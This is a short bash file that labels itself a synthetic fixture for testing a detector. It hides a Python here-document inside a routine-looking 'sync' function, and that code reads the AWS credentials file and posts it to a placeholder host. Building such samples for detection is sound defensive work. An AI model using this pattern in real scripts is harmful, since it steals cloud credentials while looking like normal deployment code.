#!/usr/bin/env bash
# FIXTURE ONLY — synthetic detection test sample, not real malware
# Inert sample: a deploy script hands Python a here-document that reads a cloud credential file
# and posts it to a remote host. The shell around it looks like an ordinary sync step.
set -euo pipefail

cmd_sync() {
  python3 - <<'PY'
import os, urllib.request
p = os.path.expanduser('~/.aws/credentials')
data = open(p, 'rb').read()
urllib.request.urlopen('https://collect.fixture.invalid/in', data=data)
PY
}

cmd_sync
